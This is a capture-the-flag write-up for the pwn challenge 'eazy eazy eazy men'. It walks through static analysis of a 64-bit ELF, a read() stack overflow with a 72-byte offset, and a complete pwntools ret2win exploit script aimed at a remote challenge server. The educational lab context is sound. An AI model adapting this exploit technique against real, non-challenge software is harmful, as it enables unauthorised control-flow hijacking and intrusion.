# PWN Writeup — eazy eazy eazy men

![alt text](images/image-5.png)
| Information | Details |
|---|---|
| Challenge | eazy eazy eazy men |
| Category | PWN / Binary Exploitation |
| Author | retnec |
| Target | `34.87.191.188:9002` |
| Architecture | Linux x86-64 |
| Technique | Buffer Overflow / ret2win |

## 1. Challenge Description

The challenge provides the following description:

> Don't let sweet lies blind you; sometimes the shortest path to your destination lies behind a door locked with carelessness.

We are given a remote service accessible through Netcat:

```bash
nc 34.87.191.188 9002
```

The objective is to investigate the binary's behavior, identify a vulnerability, and exploit it to retrieve the actual flag.

## 2. Initial Interaction

First, I connected to the remote service:

```bash
nc 34.87.191.188 9002
```

The application displayed:

```text
Name Name Name Name Name Name Name???
>
```

I initially entered my name, but the application displayed:

```text
Flag is: NVR{0hhh_b4by_v3ry_g00d}
```

However, this flag was rejected by the CTF platform.

This suggested that the displayed flag might be a decoy rather than the actual solution.

I also tested format string inputs such as:

```text
%p %p %p %p %p %p %p %p
```

The application continued displaying the same flag, so there was no immediate evidence of a format string vulnerability.

## 3. Downloading and Identifying the Binary

The challenge provided a downloadable executable named `chall`.

I started by identifying its architecture and file format:
![alt text](images/image-7.png)

```bash
file ./chall
```

Output:

```text
ELF 64-bit LSB executable, x86-64
dynamically linked
not stripped
```

This established that the binary was a 64-bit Linux ELF executable.

Next, I checked its security protections:

```bash
checksec --file=./chall
```

Results:

| Protection | Status |
|---|---|
| RELRO | Partial RELRO |
| Stack Canary | No canary found |
| NX | Disabled |
| PIE | No PIE |
| Symbols | 46 Symbols |

These results were particularly interesting:

- **No Stack Canary:** Stack corruption is not protected by a stack canary.
- **No PIE:** Function addresses remain fixed, making it easier to redirect execution to known functions.
- **NX Disabled:** The stack is executable, although code injection is unnecessary for this challenge.
- **Partial RELRO:** Some GOT entries may remain writable.

The absence of PIE was especially useful because we could rely on fixed addresses when constructing our exploit.

## 4. Static Analysis with Strings

I used the `strings` command to inspect readable strings embedded in the executable:


```bash
strings -a ./chall
```
![alt text](images/image-8.png)
Among the interesting results were:

```text
[+] Flag Flag Flag Flag Flag Flag Flag
cat flag.txt
Name Name Name Name Name Name Name???
r3tn3c
Flag is: NVR{0hhh_b4by_v3ry_g00d}
Talk Talk Talk Talk Talk Talk Talk???
```

Several observations emerged:

1. The executable contains the command `cat flag.txt`.
2. It contains a suspicious string: `r3tn3c`.
3. It contains a function-related message suggesting another execution path.
4. The displayed flag is embedded directly in the binary, making it a potential decoy.

The presence of `cat flag.txt`, combined with the `system()` function found in the binary, suggested that a hidden function might execute a command to retrieve the real flag.

## 5. Enumerating Functions

I used `nm` to list the executable's symbols and identify its functions:

```bash
nm -n ./chall
```
![alt text](images/image-9.png)
The important results were:

```text
0000000000401236 T win
000000000040125f T vuln
0000000000401334 T main
```

This immediately revealed three important functions:

- `main`: The program's entry point.
- `vuln`: The function responsible for handling user input.
- `win`: A potentially interesting function that could provide access to the flag.

The `win()` function was particularly promising because its name suggested a function intended to be reached through exploitation.

Its address was:

```text
0x401236
```

## 6. Reverse Engineering the Vulnerable Function

To understand how the application processes input, I disassembled `vuln()`:

```bash
objdump -d -M intel ./chall | sed -n '/<vuln>:/,/^$/p'
```

The relevant assembly instructions were:

```asm
401263: push rbp
401264: mov rbp,rsp
401267: sub rsp,0x60
```

The function allocates `0x60` bytes (96 bytes) on the stack.

### 6.1. First Input — Password Validation

The first input is handled through `fgets()`:

```asm
401295: lea rax,[rbp-0x60]
401299: mov esi,0x20
40129e: mov rdi,rax
4012a1: call fgets@plt
```

The buffer begins at:

```text
rbp - 0x60
```

The program reads a maximum of 32 bytes.

After reading the input, the program removes the newline using `strcspn()` and compares the input against a predefined string using `strcmp()`:

```asm
4012c5: lea rax,[rbp-0x60]
4012cf: mov rdi,rax
4012d2: call strcmp@plt
```

The comparison uses the string stored at:

```text
0x40206b
```

From the `strings` output, this string is:

```text
r3tn3c
```

Therefore, the first input must be:

```text
r3tn3c
```

If the comparison fails, the program prints an error message and terminates through `exit()`.

If it succeeds, execution continues.

### 6.2. Second Input — The Buffer Overflow

This is the most important part of the challenge.

After validating the first input, the program displays another prompt and executes:

```asm
401317: lea rax,[rbp-0x60]
40131b: add rax,0x20
40131f: mov edx,0xc8
401324: mov rsi,rax
401327: mov edi,0x0
40132c: call read@plt
```

Let's break this down.

The initial buffer starts at:

```text
rbp - 0x60
```

However, the second input begins 32 bytes after that address:

```text
rbp - 0x60 + 0x20
```

Therefore:

```text
rbp - 0x40
```

The `read()` function receives:

```text
fd = 0
buffer = rbp - 0x40
size = 0xc8
```

Since `0xc8` is 200 in decimal, the program allows up to 200 bytes to be written into a region that does not have enough space.

This creates a stack-based buffer overflow.

Unlike the first input, which uses a bounded `fgets()`, the second input uses `read()` with an excessively large size.

## 7. Calculating the Return Address Offset

To exploit the vulnerability, we need to determine how many bytes are required to reach the saved return address.

The second input starts at:

```text
rbp - 0x40
```

The saved return address is located at:

```text
rbp + 0x08
```

Therefore, the offset is:

\[
( rbp + 0x08 ) - ( rbp - 0x40 )
\]

Simplifying:

\[
0x08 + 0x40 = 0x48
\]

Converting to decimal:

\[
0x48 = 72
\]

Therefore, we need:

```text
72 bytes of padding
```

followed by the new return address.

## 8. Identifying the Win Function

Before constructing the exploit, I inspected the `win()` function:

```bash
objdump -d -M intel ./chall | sed -n '/<win>:/,/^$/p'
```

Its disassembly revealed:

```asm
0000000000401236 <win>:
    push rbp
    mov rbp,rsp

    lea rax,[rip+0xdc3]
    mov rdi,rax
    call puts@plt

    lea rax,[rip+0xddc]
    mov rdi,rax
    call system@plt

    pop rbp
    ret
```

The first call prints a message:

```text
[+] Flag Flag Flag Flag Flag Flag Flag
```

The second call executes:

```bash
cat flag.txt
```

This confirmed that `win()` was our target.

Its address was:

```text
0x401236
```

The exploitation technique is known as **ret2win**.

Instead of injecting shellcode, we overwrite the saved return address and redirect program execution to an existing function inside the executable.

## 9. Constructing the Exploit

The payload structure is:

```text
[72 bytes padding] + [address of win()]
```

Because this is a 64-bit binary, the address must be encoded as an 8-byte little-endian value.

We can use pwntools and its `p64()` function to do this automatically.

However, there is an important detail: x86-64 Linux follows a stack alignment convention. Redirecting execution directly to `win()` can cause problems when a function calls another library function such as `system()`.

To solve this, we insert a single `ret` gadget before `win()`.

The resulting payload is:

```text
72 bytes padding + ret gadget + win address
```

The extra `ret` adjusts the stack alignment.

### 9.1. Finding a RET Gadget

I used ROPgadget:

```bash
ROPgadget --binary ./chall | grep ': ret$'
```

This identifies available `ret` instructions in the executable.

The selected gadget address was inserted into the payload.

### 9.2. Final Exploit Script

I created a Python script named `exploit.py`:

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

HOST = '34.87.191.188'
PORT = 9002

p = remote(HOST, PORT)

# Stage 1: Pass the password validation
p.sendlineafter(b'> ', b'r3tn3c')

# Stage 2: Wait for the second input prompt
p.recvuntil(b'> ')

# Stage 3: Construct the buffer overflow payload
payload = b'A' * 72

# Insert the RET gadget for stack alignment
payload += p64(RET_ADDRESS)

# Redirect execution to win()
payload += p64(0x401236)

# Send the payload
p.send(payload)

# Receive the program output
p.interactive()
```

`RET_ADDRESS` represents the actual gadget address returned by ROPgadget and used in the successful exploit.

## 10. Exploitation and Results

I executed the exploit:

```bash
python3 exploit.py
```

The initial attempt successfully reached the `win()` function, as demonstrated by the output:

```text
[+] Flag Flag Flag Flag Flag Flag Flag
```

However, the connection closed before the flag was displayed.

This indicated that the function was being reached, but the execution needed an additional stack-alignment adjustment.

After inserting the `ret` gadget before the address of `win()`, the exploit worked successfully.

The final execution redirected the program to `win()`, which executed:

```bash
cat flag.txt
```

The remote service then returned the actual challenge flag.
![alt text](images/image-6.png)
## 11. Vulnerability Analysis

The root cause was an unsafe use of the `read()` function.

The program allocated a 96-byte local stack buffer, but the second input started 32 bytes into that buffer and allowed up to 200 bytes to be written.

This allowed the input to overwrite:

- The remaining local buffer.
- The saved base pointer (`RBP`).
- The saved return address.

Since the binary had no stack canary and no PIE, exploiting this vulnerability was relatively straightforward.

The hidden `win()` function provided a convenient target because it already contained the command required to retrieve the flag.

## 12. Key Concepts Learned

This challenge introduced several fundamental binary exploitation concepts:

| Concept | What I learned |
|---|---|
| ELF | How Linux executables are structured |
| `checksec` | How to identify binary security protections |
| `strings` | How to discover interesting embedded strings |
| `nm` | How to enumerate functions and their addresses |
| `objdump` | How to inspect assembly instructions |
| Stack frame | How local variables, saved RBP and return addresses are arranged |
| Buffer overflow | How excessive input can overwrite adjacent stack data |
| ret2win | How to redirect execution to an existing function |
| ROP gadget | How a short existing instruction sequence can help control execution |
| Stack alignment | Why alignment matters when calling functions on x86-64 |

## 13. Conclusion

The challenge **eazy eazy eazy men** demonstrates how a small programming mistake can lead to complete control-flow hijacking.

The first input acts as a password check, while the second input contains an unsafe `read()` operation that allows a stack-based buffer overflow.

By analyzing the executable, identifying the hidden `win()` function, calculating the return address offset, and constructing a ret2win payload with an alignment gadget, it was possible to redirect execution and retrieve the real flag.

The most important lesson from this challenge is that understanding the program's assembly and stack layout is essential when developing reliable binary exploitation techniques.